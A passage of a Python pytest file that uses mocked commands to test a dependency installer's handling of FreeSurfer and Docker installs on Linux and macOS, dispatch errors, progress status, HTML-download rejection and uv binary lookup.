    monkeypatch.setattr(Path, "glob", lambda self, pat: real_glob(home.parent, pat) if str(self) == "/usr/local/freesurfer" else real_glob(self, pat))
    (home / "bin").mkdir(parents=True)
    (home / "bin" / "recon-all").touch()
    monkeypatch.setenv("FREESURFER_HOME", "/placeholder")
    assert di._install_freesurfer("dep", tmp_path)
    assert urls[0].endswith("freesurfer_ubuntu24-8.2.0_amd64.deb")
    assert cmds[0][:4] == ["pkexec", "apt-get", "install", "-y"]
    assert paths.read_tool_config()["freesurfer_home"] == str(home)
    import os
    assert os.environ["FREESURFER_HOME"] == str(home)


def test_install_freesurfer_linux_pkexec_missing_and_failed(paths, fake_exec, monkeypatch, tmp_path):
    _status()
    monkeypatch.setattr(di.platform, "system", lambda: "Linux")
    monkeypatch.setattr(di.platform, "machine", lambda: "x86_64")
    monkeypatch.setattr(Path, "read_text", lambda self, *a, **k: 'ID=ubuntu\nVERSION_ID="22.04"\n')
    monkeypatch.setattr(di, "_download", lambda *a, **k: None)
    fake_exec.which_missing.add("pkexec")
    assert di._install_freesurfer("dep", tmp_path) is False
    assert "pkexec" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]
    fake_exec.which_missing.discard("pkexec")
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 1)
    assert di._install_freesurfer("dep", tmp_path) is False
    assert "package installation failed" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 0)
    monkeypatch.setattr(Path, "glob", lambda self, pat: iter(()))
    assert di._install_freesurfer("dep", tmp_path) is False
    assert "recon-all not found" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]


def test_install_freesurfer_mac_admin_install(paths, monkeypatch, tmp_path):
    _status()
    monkeypatch.setattr(di.platform, "system", lambda: "Darwin")
    monkeypatch.setattr(di.platform, "machine", lambda: "arm64")
    monkeypatch.setattr(di, "_download", lambda *a, **k: None)
    cmds = []
    monkeypatch.setattr(di, "_stream_command", lambda k, argv, **kw: cmds.append([str(a) for a in argv]) or 0)
    monkeypatch.setattr(Path, "glob", lambda self, pat: iter(()))
    assert di._install_freesurfer("dep", tmp_path) is False
    assert cmds[0][0] == "osascript" and "installer -pkg" in cmds[0][2]
    monkeypatch.setattr(di, "_stream_command", lambda *a, **k: 1)
    assert di._install_freesurfer("dep", tmp_path) is False
    assert "package installation failed" in di.DEP_INSTALL_STATUS["dep"]["error_msg"]


# ------------------------------------------------------ installer dispatch

def test_install_installer_dispatch_and_errors(monkeypatch):
    _status("docker")
    monkeypatch.setattr(di.platform, "system", lambda: "Windows")
    assert di._install_installer("docker", {}) is False
    assert "not supported" in di.DEP_INSTALL_STATUS["docker"]["error_msg"]

    monkeypatch.setattr(di.platform, "system", lambda: "Darwin")
    monkeypatch.setattr(di, "_install_docker_mac", lambda k, w: True)
    assert di._install_installer("docker", {}) is True
    monkeypatch.setattr(di.platform, "system", lambda: "Linux")
    monkeypatch.setattr(di, "_install_docker_linux", lambda k, w: False)
    assert di._install_installer("docker", {}) is False
    monkeypatch.setattr(di, "_install_freesurfer", lambda k, w: True)
    assert di._install_installer("freesurfer", {}) is True
    assert di._install_installer("mystery", {}) is False
    assert "No installer" in di.DEP_INSTALL_STATUS["mystery"]["error_msg"]

    def unsupported(k, w):
        raise di.UnsupportedPlatform("nope")
    monkeypatch.setattr(di, "_install_freesurfer", unsupported)
    assert di._install_installer("freesurfer", {}) is False
    assert di.DEP_INSTALL_STATUS["freesurfer"]["error_msg"] == "nope"

    def explode(k, w):
        raise RuntimeError("kaboom")
    monkeypatch.setattr(di, "_install_freesurfer", explode)
    assert di._install_installer("freesurfer", {}) is False
    assert "kaboom" in di.DEP_INSTALL_STATUS["freesurfer"]["error_msg"]


def test_final_hint(monkeypatch):
    monkeypatch.setattr(di.platform, "system", lambda: "Darwin")
    assert "Docker Desktop" in di._final_hint("docker")
    monkeypatch.setattr(di.platform, "system", lambda: "Linux")
    assert "docker group" in di._final_hint("docker")
    monkeypatch.setattr(core, "resolve_freesurfer_license", lambda: None)
    assert di._final_hint("freesurfer") == core.FREESURFER_LICENSE_SETUP_HINT
    monkeypatch.setattr(core, "resolve_freesurfer_license", lambda: "/lic")
    assert di._final_hint("freesurfer") is None
    assert di._final_hint("other") is None


# --------------------------------------------------------- thread driver

def _deps(monkeypatch, dep):
    monkeypatch.setattr(core, "OPTIONAL_DEPENDENCIES", {"d": dep})


def test_thread_pip_success_and_verify_failure(monkeypatch):
    _status("d")
    _deps(monkeypatch, {"name": "D", "install_type": "pip"})
    monkeypatch.setattr(di, "_install_pip", lambda k, d: True)
    monkeypatch.setattr(core, "check_optional_dependency", lambda k: {"installed": True, "version": "1.0", "error": None})
    di._install_dependency_thread("d")
    s = di.DEP_INSTALL_STATUS["d"]
    assert s["status"] == "completed" and s["progress"] == 100 and "1.0" in s["logs"][-1]
    _status("d")
    monkeypatch.setattr(core, "check_optional_dependency", lambda k: {"installed": False, "error": "nope"})
    di._install_dependency_thread("d")
    assert "verification failed: nope" in di.DEP_INSTALL_STATUS["d"]["error_msg"]


def test_thread_install_failure_short_circuits(monkeypatch):
    _status("d")
    _deps(monkeypatch, {"name": "D", "install_type": "git"})
    monkeypatch.setattr(di, "_install_git", lambda k, d: False)
    monkeypatch.setattr(core, "check_optional_dependency", lambda k: pytest.fail("must not verify"))
    di._install_dependency_thread("d")
    assert di.DEP_INSTALL_STATUS["d"]["status"] == "installing"


def test_thread_system_type(monkeypatch):
    _status("d")
    _deps(monkeypatch, {"name": "D", "install_type": "system", "install_command": "brew install d"})
    got = []
    monkeypatch.setattr(di, "_stream_command", lambda k, argv, **kw: got.append(argv) or 1)
    di._install_dependency_thread("d")
    assert got == [["brew", "install", "d"]]
    assert "Failed to install D" in di.DEP_INSTALL_STATUS["d"]["error_msg"]


def test_thread_unsupported_type_and_unknown_dep_and_installer_hint(monkeypatch):
    _status("d")
    _deps(monkeypatch, {"name": "D", "install_type": "weird"})
    di._install_dependency_thread("d")
    assert "Unsupported install type" in di.DEP_INSTALL_STATUS["d"]["error_msg"]
    di._install_dependency_thread("missing")
    assert di.DEP_INSTALL_STATUS["missing"]["status"] == "error"
    _status("d")
    _deps(monkeypatch, {"name": "D", "install_type": "installer"})
    monkeypatch.setattr(di, "_install_installer", lambda k, d: True)
    monkeypatch.setattr(di, "_final_hint", lambda k: "HINT")
    monkeypatch.setattr(core, "check_optional_dependency", lambda k: {"installed": True, "version": None})
    di._install_dependency_thread("d")
    assert di.DEP_INSTALL_STATUS["d"]["logs"][-1] == "HINT"


def test_install_docker_mac_hdiutil_argv_and_retry(monkeypatch, tmp_path):
    _status()
    monkeypatch.setattr(di, "_host_machine", lambda: "arm64")
    downloads = []
    monkeypatch.setattr(di, "_download", lambda k, url, dest, **kw: downloads.append(url))
    monkeypatch.setattr(di, "verify_docker_app", lambda k, a: None)
    cmds = []

    def stream(k, argv, **kw):
        cmds.append([str(a) for a in argv])
        if argv[:2] == ["hdiutil", "attach"]:
            if len([c for c in cmds if c[:2] == ["hdiutil", "attach"]]) == 1:
                return 1  # first mount fails (corrupt download): retry once
            (tmp_path / "mnt" / "Docker.app").mkdir(parents=True, exist_ok=True)
        return 0
    monkeypatch.setattr(di, "_stream_command", stream)
    assert di._install_docker_mac("dep", tmp_path)
    assert len(downloads) == 2
    attach = [c for c in cmds if c[:2] == ["hdiutil", "attach"]]
    assert len(attach) == 2
    for flag in ("-nobrowse", "-noverify", "-noautoopen", "-readonly"):
        assert flag in attach[0]
    assert attach[0][attach[0].index("-mountpoint") + 1] == str(tmp_path / "mnt")
    assert not any(c[0] == "brew" for c in cmds)


def test_download_rejects_html(monkeypatch, tmp_path):
    class R:
        headers = {}
        def __init__(s): s.b = [b"<!DOCTYPE html><html>err</html>", b""]
        def read(s, n): return s.b.pop(0)
        def __enter__(s): return s
        def __exit__(s, *a): return False
    monkeypatch.setattr(di.urllib.request, "urlopen", lambda *a, **k: R())
    with pytest.raises(IOError, match="web page"):
        di._download("dep", "https://x/y", tmp_path / "f")


def test_uv_binary_prefers_the_backend_venv(tmp_path, monkeypatch):
    fake_python = tmp_path / "bin" / "python"
    fake_python.parent.mkdir()
    uv = fake_python.parent / "uv"
    uv.write_text("#!/bin/sh\n")
    uv.chmod(0o755)
    monkeypatch.setattr(di.sys, "executable", str(fake_python))
    monkeypatch.setattr(di.shutil, "which", lambda n: "/usr/bin/uv")
    assert di.uv_binary() == str(uv)
    uv.unlink()
    assert di.uv_binary() == "/usr/bin/uv"
